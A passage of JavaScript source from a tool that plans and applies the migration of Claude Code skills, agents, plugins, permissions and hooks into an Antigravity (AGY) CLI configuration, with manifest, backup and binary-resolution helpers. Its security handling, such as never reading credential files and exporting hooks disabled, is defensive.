      );
      const mdAgentFiles = agentFiles.filter((af) => af.relPath.toLowerCase().endsWith('.md'));

      if (!options.includeAgents) {
        for (const af of mdAgentFiles) {
          parity.agents.discovered += 1;
          stayingAgentPaths.push(af.source);
        }
      } else if (effectiveAgentsMode === 'link') {
        const droppedLowerMap = new Map(AGENT_DROPPED_FIELDS.map((f) => [f.toLowerCase(), f]));
        const foundIgnoredFields = new Set();
        let nonDeniedCount = 0;

        for (const af of mdAgentFiles) {
          parity.agents.discovered += 1;
          const relNoExt = af.relPath.slice(0, -3);
          const baseSlug = safeSlug(relNoExt);
          if (isDeniedName(baseSlug, denySetLower)) {
            skippedDenied.push({
              category: 'custom_agent',
              name: relNoExt,
              source: af.source,
              reason: 'Excluded via self-delegation / recursive-import denylist.',
            });
            continue;
          }
          nonDeniedCount += 1;
          const parsed = parseFrontmatter(readUtf8Safe(af.source));
          for (const key of parsed.keys) {
            const canonical = droppedLowerMap.get(key.toLowerCase());
            if (canonical) foundIgnoredFields.add(canonical);
          }
        }

        if (nonDeniedCount > 0) {
          const posixAgentsDir = toPosixPath(agentsDir);
          const ignoredList =
            foundIgnoredFields.size > 0
              ? [...foundIgnoredFields].sort().join(', ')
              : 'disallowedTools, permissionMode, hooks, mcpServers';
          warnings.push({
            category: 'agent_link_frontmatter',
            target: paths.agentsJsonPath,
            message: `Live-linking ~/.claude/agents via agents.json avoids duplication, but Claude-specific frontmatter keys (${ignoredList}) are ignored by AGY.`,
          });

          const ptrStatus = stageJsonArrayPointer(
            paths.agentsJsonPath,
            agentsDir,
            'custom_agents_link',
            `Register live Claude custom agents directory (${posixAgentsDir}) in agents.json with self-delegation exclude list (zero copy)`,
            'agents_json'
          );
          if (ptrStatus === 'planned') parity.agents.planned += nonDeniedCount;
          else parity.agents.unchanged += nonDeniedCount;
        }
      } else {
        for (const af of mdAgentFiles) {
          parity.agents.discovered += 1;
          const relNoExt = af.relPath.slice(0, -3);
          const baseSlug = safeSlug(relNoExt);
          if (isDeniedName(baseSlug, denySetLower)) {
            skippedDenied.push({
              category: 'custom_agent',
              name: relNoExt,
              source: af.source,
              reason: 'Excluded via self-delegation / recursive-import denylist.',
            });
            continue;
          }
          const { slug: finalSlug, collided } = allocateUniqueSlug(baseSlug, usedUserAgentSlugs);
          if (collided) {
            warnings.push({
              category: 'agent_collision',
              target: af.source,
              message: `Custom agent "${af.relPath}" collided with "${baseSlug}"; written as agents/${finalSlug}.md.`,
            });
          }
          const converted = convertCustomAgentMarkdown(finalSlug, readUtf8Safe(af.source), af.source, warnings);
          needsClaudeUserPlugin = true;
          const st = stageTextFile(
            path.join(claudeUserPluginDir, 'agents', `${finalSlug}.md`),
            converted.agentMd,
            'custom_agent',
            `Translate custom agent ${af.relPath} -> claude-user/agents/${finalSlug}.md`
          );
          if (st === 'unchanged') parity.agents.unchanged += 1;
          else parity.agents.planned += 1;
        }
      }
    }
  }

  if (stayingAgentPaths.length > 0) {
    stayingAgentPaths.sort((a, b) => a.localeCompare(b));
    staysBehind.push({
      category: 'custom_agents',
      paths: stayingAgentPaths,
      count: stayingAgentPaths.length,
      reason:
        'Custom Claude agents stay behind by default because fields such as disallowedTools, permissionMode, hooks, and mcpServers do not translate 1:1 to AGY without lossy behavior. Pass --include-agents (with --agents-mode convert or --agents-mode link) to opt in.',
    });
  }

  // Ensure claude-user/plugin.json whenever claude-user has any planned artifact
  if (needsClaudeUserPlugin) {
    stageTextFile(
      path.join(claudeUserPluginDir, 'plugin.json'),
      `${JSON.stringify({ name: 'claude-user' }, null, 2)}\n`,
      'claude_user_plugin',
      'Create isolated claude-user plugin manifest'
    );
  }

  // 8d. Claude settings (model, effortLevel, env) — report key presence only, NEVER env values!
  const claudeOnlySettingsKeys = new Set();
  for (const sf of loadedSettings) {
    if (sf.data.model !== undefined) claudeOnlySettingsKeys.add('model');
    if (sf.data.effortLevel !== undefined) claudeOnlySettingsKeys.add('effortLevel');
    if (sf.data.env && typeof sf.data.env === 'object' && Object.keys(sf.data.env).length > 0) {
      claudeOnlySettingsKeys.add('env');
    }
  }
  if (claudeOnlySettingsKeys.size > 0) {
    staysBehind.push({
      category: 'claude_settings',
      keys: [...claudeOnlySettingsKeys].sort(),
      reason: 'Claude Code runtime settings (model, effortLevel, env) remain in Claude Code and are not migrated.',
    });
  }

  // Build structured 12-category parity matrix with sync_mode
  const resolveStandardStatus = (entry) => {
    if (entry.planned > 0) return 'planned';
    if (entry.unchanged > 0) return 'up_to_date';
    if (entry.discovered > 0) return 'skipped';
    return 'none';
  };

  const parityMatrix = [
    {
      asset: 'skills',
      status: resolveStandardStatus(parity.skills),
      sync_mode: useJsonRegistry ? 'live_pointer' : 'snapshot_copy',
      discovered: parity.skills.discovered,
      planned: parity.skills.planned,
      opt_in_flag: useJsonRegistry ? null : '--experimental-json-registry',
      note: useJsonRegistry
        ? 'Live skills.json pointers are opt-in: both skills.json and directory discovery are documented, but copied files stay the default for portability. Standalone skills go to the claude-user plugin, plugin skills to plugins/claude-<slug>/.'
        : 'Copies skills into AGY directories by default. Pass --experimental-json-registry to register ~/.gemini/config/skills.json live pointers instead; both locations are documented by Antigravity.',
    },
    {
      asset: 'commands',
      status: resolveStandardStatus(parity.commands),
      sync_mode: 'generated_adapter',
      discovered: parity.commands.discovered,
      planned: parity.commands.planned,
      opt_in_flag: '--include-repos',
      note: 'Converts ~/.claude/commands/**/*.md into claude-user/skills/cmd-<slug>/SKILL.md. Pass --include-repos to also convert <repo>/.claude/commands/**/*.md into <repo>/.agents/plugins/claude-project/skills/.',
    },
    {
      asset: 'rules',
      status: resolveStandardStatus(parity.rules),
      sync_mode: 'live_pointer',
      discovered: parity.rules.discovered,
      planned: parity.rules.planned,
      opt_in_flag: '--include-repos',
      note: 'Generates zero-duplication @[...] live pointers in claude-user/rules/ (translating paths: to trigger: glob + globs:). Pass --include-repos to also link <repo>/.claude/rules/**/*.md.',
    },
    {
      asset: 'claude_md',
      status: resolveStandardStatus(parity.claude_md),
      sync_mode: 'live_pointer',
      discovered: parity.claude_md.discovered,
      planned: parity.claude_md.planned,
      opt_in_flag: '--include-repos',
      note: 'Live @[...] pointer referencing ~/.claude/CLAUDE.md via always_on rule in claude-user. Pass --include-repos to append @[CLAUDE.md](CLAUDE.md) pointers to <repo>/AGENTS.md (zero symlinks).',
    },
    {
      asset: 'mcp_servers',
      status: resolveStandardStatus(parity.mcp_servers),
      sync_mode: 'snapshot_copy',
      discovered: parity.mcp_servers.discovered,
      planned: parity.mcp_servers.planned,
      opt_in_flag: '--include-repos',
      note: 'Copies compatible stdio and Streamable HTTP servers into isolated claude-user/mcp_config.json without overwriting existing AGY config. Pass --include-repos to include <repo>/.mcp.json.',
    },
    {
      asset: 'plugins',
      status: resolveStandardStatus(parity.plugins),
      sync_mode: useNativeImport
        ? 'snapshot_copy'
        : useJsonRegistry
          ? 'live_pointer'
          : 'snapshot_copy',
      discovered: parity.plugins.discovered,
      planned: parity.plugins.planned,
      opt_in_flag: '--experimental-json-registry / --use-native-import',
      note: useNativeImport
        ? 'Native import (--use-native-import): stages enabled non-denied plugins in isolated temp HOME, runs official `agy plugin import claude`, enforces denylist, and disables any imported hooks.json -> hooks.proposed.json.'
        : useJsonRegistry
          ? 'Experimental live pointers (--experimental-json-registry): registers <plugin>/skills directly in ~/.gemini/config/skills.json (zero copy) and emits adapters in plugins/claude-<slug>/ for commands, MCP, and disabled hooks.'
          : 'Copies plugin skills, converted commands, MCP (${PLUGIN_ROOT}), and disabled hooks.proposed.json into ~/.gemini/config/plugins/claude-<slug>/ (documented AGY directory discovery).',
    },
    {
      asset: 'agents',
      status: !options.includeAgents ? 'opt_in' : resolveStandardStatus(parity.agents),
      sync_mode: !options.includeAgents
        ? 'opt_in_available'
        : effectiveAgentsMode === 'link'
          ? 'live_pointer'
          : 'generated_adapter',
      discovered: parity.agents.discovered,
      planned: parity.agents.planned,
      opt_in_flag: '--include-agents [--agents-mode convert|link]',
      note: !options.includeAgents
        ? 'Stays behind by default due to Claude-only fields (disallowedTools, permissionMode, hooks, mcpServers). Pass --include-agents (--agents-mode convert or link) to opt in.'
        : effectiveAgentsMode === 'link'
          ? 'Live-linked (--include-agents --agents-mode link): registers ~/.claude/agents directly in ~/.gemini/config/agents.json (zero duplication; Claude-only frontmatter keys are ignored by AGY).'
          : 'Best-effort translation (--include-agents --agents-mode convert): sets subagent: true, maps tools/models, and emits warnings for every dropped Claude-only field.',
    },
    {
      asset: 'user_memory',
      status: !options.includeUserMemory
        ? 'opt_in'
        : parity.user_memory.planned > 0
          ? 'planned'
          : parity.user_memory.unchanged > 0
            ? 'up_to_date'
            : parity.user_memory.collision
              ? 'skipped'
              : 'none',
      sync_mode: !options.includeUserMemory ? 'opt_in_available' : 'snapshot_copy',
      discovered: parity.user_memory.discovered,
      planned: parity.user_memory.planned,
      opt_in_flag: '--include-user-memory',
      note: options.includeUserMemory
        ? 'Machine-local home auto-memory migrated into claude-user/rules/claude-memory-*.md (chunked at 24,000 bytes). Repo auto-memory ALWAYS stays behind and is never copied into git-tracked repos.'
        : 'Private auto-memory stays behind by default. Pass --include-user-memory to migrate ONLY machine-local home memory into claude-user/rules/; repo auto-memory is NEVER copied into git-tracked repos.',
    },
    {
      asset: 'hooks',
      status: 'review_only',
      sync_mode: 'generated_adapter',
      discovered: parity.hooks.discovered,
      planned: parity.hooks.planned,
      opt_in_flag: null,
      note: 'Never auto-enabled. Exported strictly disabled ("enabled": false) to hooks.proposed.json for manual porting from Claude snake_case/exit-2 to AGY camelCase/exit-0 JSON.',
    },
    {
      asset: 'permissions',
      status:
        applyPermissions === 'off'
          ? 'review_only'
          : parity.permissions.applied_rules > 0
            ? 'planned'
            : parity.permissions.unchanged > 0
              ? 'up_to_date'
              : parity.permissions.discovered > 0
                ? 'review_only'
                : 'none',
      sync_mode: applyPermissions === 'off' ? 'live_runtime_sync' : 'generated_adapter',
      discovered: parity.permissions.discovered,
      planned: parity.permissions.planned,
      opt_in_flag: '--apply-permissions off|deny-ask|all',
      note:
        applyPermissions === 'off'
          ? 'Review-only default: writes proposed-permissions.json + MIGRATION_NOTES.md without touching settings.json. For live zero-sync translated-subset permissions, set userConfig.sync_claude_permissions to "deny-ask" (tightening-only) or "all" (full scoped allow/ask/deny, blocking broad wildcards) in Claude Code plugin settings (uses AGY official session-only --settings flag within ToS Clause 6), or pass --apply-permissions deny-ask|all.'
          : applyPermissions === 'deny-ask'
            ? 'Safe tightening-only merge (--apply-permissions deny-ask): merges ONLY translated deny/ask rules into ~/.gemini/antigravity-cli/settings.json (Windows v1.5.8+ anchored regex + normalized paths; surgically reversible via --uninstall). Live zero-sync is also available via userConfig.sync_claude_permissions ("deny-ask" or "all").'
            : 'Full scoped merge (--apply-permissions all): merges translated deny, ask, and scoped allow rules into ~/.gemini/antigravity-cli/settings.json after --plan-id approval (refuses overly broad wildcards like Bash(*), Write(*); surgically reversible via --uninstall). Live zero-sync is also available via userConfig.sync_claude_permissions ("deny-ask" or "all").',
    },
    {
      asset: 'credentials',
      status: 'never_migrated',
      sync_mode: 'intentionally_skipped',
      discovered: parity.credentials.discovered,
      planned: 0,
      opt_in_flag: null,
      note: 'Security invariant: ~/.claude/.credentials.json, credentials.json, and auth.json are existence-checked only and never opened, read, or migrated.',
    },
    {
      asset: 'sessions',
      status: 'never_migrated',
      sync_mode: 'intentionally_skipped',
      discovered: parity.sessions.discovered,
      planned: 0,
      opt_in_flag: null,
      note: 'Claude Code session histories (~/.claude/projects/*/*.jsonl) are counted only and never opened or migrated.',
    },
  ];

  filterPlanByOnly({
    onlyCategories: onlyCategorySet(options.only),
    filesToWrite,
    copiedPluginFiles,
    jsonMerges,
    permissionMerges,
    nativePluginImports,
    agentsMdAppends,
    unchangedItems,
    parity,
  });

  // Sort all plan operations deterministically
  filesToWrite.sort((a, b) => a.path.localeCompare(b.path));
  copiedPluginFiles.sort((a, b) => a.target.localeCompare(b.target));
  jsonMerges.sort(
    (a, b) => a.path.localeCompare(b.path) || String(a.entry?.path || '').localeCompare(String(b.entry?.path || ''))
  );
  permissionMerges.sort((a, b) => a.path.localeCompare(b.path));
  nativePluginImports.sort((a, b) => a.fullKey.localeCompare(b.fullKey));
  agentsMdAppends.sort((a, b) => a.path.localeCompare(b.path));

  // Record the repository each project write belongs to so apply can re-check
  // containment against the real path, not just the plan-time string.
  const repoRootsReal = resolvedRepos.map((repo) => safeRealpath(repo));
  for (const op of [...filesToWrite, ...agentsMdAppends]) {
    const absolute = path.resolve(op.path);
    const root = repoRootsReal.find((candidate) => isInsideRoot(candidate, absolute));
    if (root) op.containment_root = root;
  }

  const planHashPayload = {
    mode: 'migrate',
    agents_mode: effectiveAgentsMode,
    apply_permissions: applyPermissions,
    use_native_import: useNativeImport,
    files_to_write: filesToWrite.map((f) => ({
      path: f.path,
      action: f.action,
      content: f.content,
      containment_root: f.containment_root || null,
    })),
    copied_plugin_files: copiedPluginFiles.map((f) => ({
      source: f.source,
      target: f.target,
      sha256: f.sha256,
    })),
    json_merges: jsonMerges.map((m) => ({
      path: m.path,
      path_key: m.path_key,
      entry: m.entry,
    })),
    permission_merges: permissionMerges.map((pm) => ({
      path: pm.path,
      mode: pm.mode,
      allow: pm.allow,
      ask: pm.ask,
      deny: pm.deny,
    })),
    native_plugin_imports: nativePluginImports.map((ni) => ({
      full_key: ni.fullKey,
      install_path: ni.installPath,
      target_plugin_name: ni.targetPluginName,
      target_plugin_dir: ni.targetPluginDir,
      content_sha256: ni.contentSha256,
    })),
    agents_md_appends: agentsMdAppends.map((a) => ({
      path: a.path,
      lines: a.lines,
      create_if_missing: a.create_if_missing,
      containment_root: a.containment_root || null,
    })),
  };

  const planId = computePlanId(planHashPayload);

  const plannedChanges = [
    ...jsonMerges.map((m) => ({ type: 'json_merge', target: m.path, detail: m.detail })),
    ...permissionMerges.map((pm) => ({
      type: 'permission_merge',
      target: pm.path,
      mode: pm.mode,
      allow_count: pm.allow.length,
      ask_count: pm.ask.length,
      deny_count: pm.deny.length,
      detail: pm.detail,
    })),
    ...nativePluginImports.map((ni) => ({
      type: 'native_plugin_import',
      target: ni.targetPluginDir,
      source: ni.installPath,
      plugin: ni.fullKey,
      detail: ni.detail,
    })),
    ...filesToWrite.map((f) => ({ type: f.action === 'create' ? 'create_file' : 'update_file', target: f.path, detail: f.detail })),
    ...copiedPluginFiles.map((f) => ({ type: 'copy_file', target: f.target, source: f.source, detail: f.detail })),
    ...agentsMdAppends.map((a) => ({
      type: a.create_if_missing ? 'create_agents_md' : 'append_agents_md',
      target: a.path,
      lines: a.lines,
      detail: a.detail,
    })),
  ];

  return {
    paths,
    agents_mode: effectiveAgentsMode,
    apply_permissions: applyPermissions,
    use_native_import: useNativeImport,
    plan_id: planId,
    plan_hash_payload: planHashPayload,
    operations: {
      files_to_write: filesToWrite,
      copied_plugin_files: copiedPluginFiles,
      json_merges: jsonMerges,
      permission_merges: permissionMerges,
      native_plugin_imports: nativePluginImports,
      agents_md_appends: agentsMdAppends,
    },
    planned_changes: plannedChanges,
    unchanged: unchangedItems,
    compatibility_warnings: warnings,
    you_check: youCheck,
    stays_behind: staysBehind,
    skipped_denied: skippedDenied,
    parity_matrix: parityMatrix,
    exclude_list: excludeList,
  };
}

// ---------------------------------------------------------------------------
// Manifest & Backup Management (strictly OUTSIDE plugins/)
// ---------------------------------------------------------------------------

function loadManifest(manifestPath) {
  if (!isRegularFile(manifestPath)) {
    return {
      version: 1,
      created_at: new Date().toISOString(),
      updated_at: new Date().toISOString(),
      last_plan_id: null,
      apply_state: null,
      created_files: [],
      modified_files: [],
      created_dirs: [],
      modified_json_entries: [],
      modified_permission_rules: [],
      appended_lines: [],
      backups: [],
    };
  }
  const parsed = readJsonSafe(manifestPath);
  if (!parsed.ok || !parsed.data || typeof parsed.data !== 'object') {
    throw new Error(`Existing manifest is unreadable (${manifestPath}): ${parsed.error || 'invalid JSON'}`);
  }
  return {
    version: 1,
    created_at: parsed.data.created_at || new Date().toISOString(),
    updated_at: parsed.data.updated_at || new Date().toISOString(),
    last_plan_id: parsed.data.last_plan_id || null,
    apply_state: typeof parsed.data.apply_state === 'string' ? parsed.data.apply_state : null,
    created_files: Array.isArray(parsed.data.created_files) ? parsed.data.created_files : [],
    modified_files: Array.isArray(parsed.data.modified_files) ? parsed.data.modified_files : [],
    created_dirs: Array.isArray(parsed.data.created_dirs) ? parsed.data.created_dirs : [],
    modified_json_entries: Array.isArray(parsed.data.modified_json_entries) ? parsed.data.modified_json_entries : [],
    modified_permission_rules: Array.isArray(parsed.data.modified_permission_rules)
      ? parsed.data.modified_permission_rules
      : [],
    appended_lines: Array.isArray(parsed.data.appended_lines) ? parsed.data.appended_lines : [],
    backups: Array.isArray(parsed.data.backups) ? parsed.data.backups : [],
  };
}

function saveManifest(manifestPath, manifest) {
  manifest.updated_at = new Date().toISOString();
  atomicWriteFileSync(manifestPath, `${JSON.stringify(manifest, null, 2)}\n`, { mode: 0o600 });
}

function ensureDirTracked(dirPath, manifest, manifestPath) {
  const resolved = path.resolve(dirPath);
  if (fs.existsSync(resolved)) return;

  // Walk upward to record every newly created directory in order
  const toCreate = [];
  let cursor = resolved;
  while (!fs.existsSync(cursor)) {
    toCreate.push(cursor);
    const parent = path.dirname(cursor);
    if (parent === cursor) break;
    cursor = parent;
  }
  toCreate.reverse();

  const existingNorms = new Set(manifest.created_dirs.map(normalizePathForCompare));
  for (const d of toCreate) {
    fs.mkdirSync(d, { recursive: true });
    const norm = normalizePathForCompare(d);
    if (!existingNorms.has(norm)) {
      manifest.created_dirs.push(d);
      existingNorms.add(norm);
    }
  }
  saveManifest(manifestPath, manifest);
}

function createBackupSnapshot(backupsRoot, targetPaths, roots = []) {
  const existingTargets = [];
  const seen = new Set();
  for (const p of targetPaths) {
    const resolved = path.resolve(p);
    const norm = normalizePathForCompare(resolved);
    if (seen.has(norm)) continue;
    seen.add(norm);
    if (isRegularFile(resolved)) {
      existingTargets.push(resolved);
    }
  }

  if (existingTargets.length === 0) {
    return null;
  }

  // The destination roots this backup may be restored into are recorded with
  // it as canonical paths, so a later symlink swap is detectable instead of
  // silently moving the restore target.
  const recordedRoots = [...new Set(roots.filter(Boolean).map((root) => canonicalAbsolutePath(root)))];

  const stamp = formatBackupStamp();
  const backupDir = path.join(backupsRoot, stamp);
  const filesDir = path.join(backupDir, 'files');
  fs.mkdirSync(filesDir, { recursive: true });

  const backedUpFiles = [];
  for (let idx = 0; idx < existingTargets.length; idx += 1) {
    const original = existingTargets[idx];
    const safeBase = path.basename(original).replace(/[^A-Za-z0-9._-]/g, '_');
    const hashPrefix = sha256Hex(original).slice(0, 8);
    const backupFile = path.join(filesDir, `${String(idx).padStart(3, '0')}-${hashPrefix}-${safeBase}`);
    fs.copyFileSync(original, backupFile);
    let originalMode = null;
    if (process.platform !== 'win32') {
      try { originalMode = fs.statSync(original).mode & 0o777; } catch {}
      try { fs.chmodSync(backupFile, 0o600); } catch {}
    }
    backedUpFiles.push({ original, backup: backupFile, mode: originalMode });
  }

  atomicWriteFileSync(
    path.join(backupDir, 'backup-index.json'),
    `${JSON.stringify({ created_at: new Date().toISOString(), roots: recordedRoots, files: backedUpFiles }, null, 2)}\n`,
    { mode: 0o600 }
  );

  return {
    timestamp: new Date().toISOString(),
    backup_dir: backupDir,
    roots: recordedRoots,
    files: backedUpFiles,
  };
}

function recordCreatedFile(manifest, filePath, hash) {
  const resolved = path.resolve(filePath);
  const norm = normalizePathForCompare(resolved);
  const existing = manifest.created_files.find((f) => normalizePathForCompare(f.path) === norm);
  if (existing) {
    existing.sha256 = hash;
  } else {
    manifest.created_files.push({ path: resolved, sha256: hash });
  }
}

function recordModifiedFile(manifest, filePath, hash, action = 'overwritten') {
  if (!Array.isArray(manifest.modified_files)) {
    manifest.modified_files = [];
  }
  const resolved = path.resolve(filePath);
  const norm = normalizePathForCompare(resolved);
  const existing = manifest.modified_files.find((f) => normalizePathForCompare(f.path) === norm);
  if (existing) {
    existing.sha256 = hash;
    existing.action = action;
  } else {
    manifest.modified_files.push({ path: resolved, sha256: hash, action });
  }
}

function getEnvCaseInsensitive(env, targetKey) {
  if (!env || typeof env !== 'object') return undefined;
  if (Object.prototype.hasOwnProperty.call(env, targetKey)) return env[targetKey];
  const lower = targetKey.toLowerCase();
  for (const [k, v] of Object.entries(env)) {
    if (k.toLowerCase() === lower) return v;
  }
  return undefined;
}

function isWslRuntime(env = process.env, platform = process.platform) {
  if (platform !== 'linux') return false;
  if (getEnvCaseInsensitive(env, 'WSL_DISTRO_NAME') || getEnvCaseInsensitive(env, 'WSL_INTEROP')) {
    return true;
  }
  try {
    return /microsoft/i.test(os.release());
  } catch {
    return false;
  }
}

function isExecutableFile(filePath) {
  if (!isRegularFile(filePath)) return false;
  if (process.platform === 'win32') return true;
  try {
    fs.accessSync(filePath, fs.constants.X_OK);
    return true;
  } catch {
    return false;
  }
}

function resolveAgyBinaryForMigrate(env = process.env, platform = process.platform) {
  const isWsl = isWslRuntime(env, platform);
  const rawAgyBin = getEnvCaseInsensitive(env, 'AGY_BIN');

  if (rawAgyBin !== undefined && String(rawAgyBin).trim() !== '') {
    const trimmed = String(rawAgyBin).trim();
    if (platform === 'win32' && /\.(?:cmd|bat)$/i.test(trimmed)) {
      throw new Error(`Refusing unsafe Windows batch/cmd wrapper for AGY_BIN: ${trimmed}`);
    }
    const validated = validateCliPath(trimmed, 'AGY_BIN');
    if (isWsl && /^\/mnt\/[a-z]\//i.test(validated) && /\.exe$/i.test(validated)) {
      throw new Error(
        `Refusing Windows interop agy.exe inside WSL (${validated}); install native Linux agy inside WSL or set AGY_BIN to native Linux agy.`
      );
    }
    if (!isRegularFile(validated)) {
      throw new Error(`AGY_BIN does not point to an existing file: ${validated}`);
    }
    return validated;
  }

  if (platform === 'win32') {
    const localAppData = getEnvCaseInsensitive(env, 'LOCALAPPDATA') || path.join(os.homedir(), 'AppData', 'Local');
    const defaultWinBin = path.join(localAppData, 'agy', 'bin', 'agy.exe');
    if (isRegularFile(defaultWinBin)) {
      return path.resolve(defaultWinBin);
    }

    const rawPath = getEnvCaseInsensitive(env, 'PATH') || '';
    let foundBatchWrapper = null;
    for (const rawDir of String(rawPath).split(';')) {
      const dir = rawDir.trim().replace(/^"+|"+$/g, '');
      if (!dir) continue;
      const exeCand = path.join(dir, 'agy.exe');
      if (isRegularFile(exeCand)) {
        return path.resolve(exeCand);
      }
      if (!foundBatchWrapper) {
        for (const badExt of ['agy.cmd', 'agy.bat']) {
          const badCand = path.join(dir, badExt);
          if (isRegularFile(badCand)) {
            foundBatchWrapper = badCand;
            break;
          }
        }
      }
    }

    if (foundBatchWrapper) {
      throw new Error(
        `Refusing unsafe Windows batch/cmd wrapper found on PATH (${foundBatchWrapper}); install native agy.exe or set AGY_BIN.`
      );
    }
    throw new Error(
      'Could not locate native agy.exe binary (checked %LOCALAPPDATA%\\agy\\bin\\agy.exe and PATH). Install Antigravity CLI or set AGY_BIN.'
    );
  }

  const rawPath = getEnvCaseInsensitive(env, 'PATH') || '';
  let foundWslInterop = null;
  for (const rawDir of String(rawPath).split(':')) {
    const dir = rawDir.trim();
    if (!dir) continue;
    const cand = path.join(dir, 'agy');
    if (isExecutableFile(cand)) {
      const resolvedCand = path.resolve(cand);
      if (isWsl && /^\/mnt\/[a-z]\//i.test(resolvedCand)) {
        if (!foundWslInterop) foundWslInterop = resolvedCand;
        continue;
      }
      return resolvedCand;
    }
    if (isWsl && !foundWslInterop) {
      const exeCand = path.join(dir, 'agy.exe');
      if (isRegularFile(exeCand) && /^\/mnt\/[a-z]\//i.test(path.resolve(exeCand))) {
        foundWslInterop = path.resolve(exeCand);
      }
    }
  }

  if (isWsl && foundWslInterop) {
    throw new Error(
      `Refusing Windows interop agy binary inside WSL (${foundWslInterop}); install native Linux agy inside WSL or set AGY_BIN.`
    );
  }
  throw new Error('Could not locate native agy binary on PATH. Install Antigravity CLI or set AGY_BIN.');
}

function disableImportedHooksDoc(rawDoc) {
  const disableHookList = (list) => {
    const arr = Array.isArray(list) ? list : [list];
    return arr.map((item) => {
      if (!item || typeof item !== 'object') return item;
      const copy = { ...item, enabled: false };
      if (Array.isArray(copy.hooks)) {
        copy.hooks = copy.hooks.map((h) => (h && typeof h === 'object' ? { ...h, enabled: false } : h));
      }
      return copy;
    });
  };

  const sourceHooks =
    rawDoc && typeof rawDoc === 'object' && rawDoc.hooks && typeof rawDoc.hooks === 'object' && !Array.isArray(rawDoc.hooks)
      ? rawDoc.hooks
      : rawDoc && typeof rawDoc === 'object' && !Array.isArray(rawDoc)
        ? rawDoc
        : {};

  const disabledHooks = {};
  for (const [eventName, entries] of Object.entries(sourceHooks)) {
    if (eventName === 'enabled' || eventName === '_warning') continue;
    disabledHooks[eventName] = disableHookList(entries);
  }

  return {
    enabled: false,
    _warning:
      'DISABLED PROPOSAL ONLY (post-processed from `agy plugin import claude`). Review and verify hook scripts before enabling.',
    hooks: disabledHooks,
  };
}

function mergeDisabledHooksDocs(docs) {
  const mergedHooks = {};
  for (const rawDoc of docs) {
    const disabled = disableImportedHooksDoc(rawDoc);
    for (const [eventName, entries] of Object.entries(disabled.hooks || {})) {
      if (!mergedHooks[eventName]) mergedHooks[eventName] = [];
      mergedHooks[eventName].push(...entries);
    }
  }
  return {
    enabled: false,
    _warning:
      'DISABLED PROPOSAL ONLY (post-processed from `agy plugin import claude`). Review and verify hook scripts before enabling.',
    hooks: mergedHooks,
  };
}

function normalizeRelativeHookPath(rawPath) {
  if (typeof rawPath !== 'string') return null;
  let p = rawPath.trim().replace(/\\/g, '/');
  while (p.startsWith('./')) p = p.slice(2);
  p = p.replace(/^\/+/, '');
  return p ? p.toLowerCase() : null;
}

function isHookConfigPath(filePath) {
  const base = path.basename(filePath).toLowerCase();
  if (base === 'hooks.json' || base.endsWith('.hooks.json')) return true;
  return path.basename(path.dirname(filePath)).toLowerCase() === 'hooks' && base.endsWith('.json');
}

function isImportedHookFilePath(relPosix, customHookRelPaths) {
  const lowerRel = relPosix.toLowerCase();
  if (lowerRel === 'hooks.proposed.json') return false;
  if (lowerRel === 'hooks.json') return true;
  if (lowerRel.startsWith('hooks/') && lowerRel.endsWith('.json')) return true;
  if (path.posix.basename(lowerRel).endsWith('.hooks.json')) return true;
  if (customHookRelPaths && customHookRelPaths.has(lowerRel)) return true;
  return false;
}

function findPreExistingActiveHookFiles(destPluginDir, customHookRelPaths) {
  if (!isDirectory(destPluginDir)) return [];
  const rootReal = safeRealpath(destPluginDir);
  const visited = new Set([rootReal]);
  const existingFiles = [];
  const dummyWarnings = [];
  walkSafeContainedDirectory(
    rootReal,
    rootReal,
    '',
    existingFiles,
    dummyWarnings,
    visited,
    'native_import_symlink',
    'destination plugin'
  );
  const activeHooks = [];
  for (const f of existingFiles) {
    if (isImportedHookFilePath(f.relPath, customHookRelPaths)) {
      activeHooks.push({
        path: path.join(destPluginDir, f.relPath.split('/').join(path.sep)),
        relPath: f.relPath,
      });
    }
  }
  return activeHooks;
}

function executeNativePluginImports(nativeImports, paths, denySetLower, manifest, appliedChanges, warnings) {
  if (!Array.isArray(nativeImports) || nativeImports.length === 0) return null;

  const agyBinPath = resolveAgyBinaryForMigrate(process.env, process.platform);

  const tempRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'claude-agy-native-import-'));
  let nativeBackupRecord = null;
  try {
    const tempHome = path.join(tempRoot, 'home');
    const tempClaudeDir = path.join(tempHome, '.claude');
    const tempPluginsDir = path.join(tempClaudeDir, 'plugins');
    const tempGeminiConfigDir = path.join(tempHome, '.gemini', 'config');
    const tempAppData = path.join(tempHome, 'AppData', 'Roaming');
    const tempLocalAppData = path.join(tempHome, 'AppData', 'Local');
    fs.mkdirSync(path.join(tempGeminiConfigDir, 'plugins'), { recursive: true });
    fs.mkdirSync(tempAppData, { recursive: true });
    fs.mkdirSync(tempLocalAppData, { recursive: true });

    const stagedInstalled = {};
    const stagedEnabled = {};

    for (const item of nativeImports) {
      const currentSha = computePluginTreeSha256(item.installPath);
      if (item.contentSha256 && currentSha !== item.contentSha256) {
        throw new Error(
          `Plugin ${item.fullKey} changed since the dry-run; refusing native import. Re-run the dry-run and confirm the new plan_id.`
        );
      }
      const mktSlug = safeSlug(item.marketplace || 'local');
      const plugSlug = safeSlug(item.pluginName || item.targetPluginName);
      const stagedPlugDir = path.join(tempPluginsDir, 'cache', mktSlug, plugSlug, 'staged');
      fs.mkdirSync(stagedPlugDir, { recursive: true });

      const pluginRootReal = safeRealpath(item.installPath);
      const visitedDirs = new Set([pluginRootReal]);
      const containedFiles = [];
      walkSafeContainedDirectory(
        pluginRootReal,
        pluginRootReal,
        '',
        containedFiles,
        warnings,
        visitedDirs,
        'plugin_symlink',
        'plugin root'
      );

      for (const cf of containedFiles) {
        const dest = path.join(stagedPlugDir, cf.relPath.split('/').join(path.sep));
        fs.mkdirSync(path.dirname(dest), { recursive: true });
        fs.copyFileSync(cf.source, dest);
      }

      // Bind the bytes that were actually staged, not just the tree read above.
      const stagedSha = computePluginTreeSha256(stagedPlugDir);
      if (item.contentSha256 && stagedSha !== item.contentSha256) {
        throw new Error(
          `Plugin ${item.fullKey} changed while it was staged; refusing native import. Re-run the dry-run and confirm the new plan_id.`
        );
      }

      stagedInstalled[item.fullKey] = [{ scope: 'user', installPath: stagedPlugDir }];
      stagedEnabled[item.fullKey] = true;
    }

    atomicWriteFileSync(
      path.join(tempPluginsDir, 'installed_plugins.json'),
      `${JSON.stringify({ version: 2, plugins: stagedInstalled }, null, 2)}\n`
    );
    atomicWriteFileSync(
      path.join(tempClaudeDir, 'settings.json'),
      `${JSON.stringify({ enabledPlugins: stagedEnabled }, null, 2)}\n`
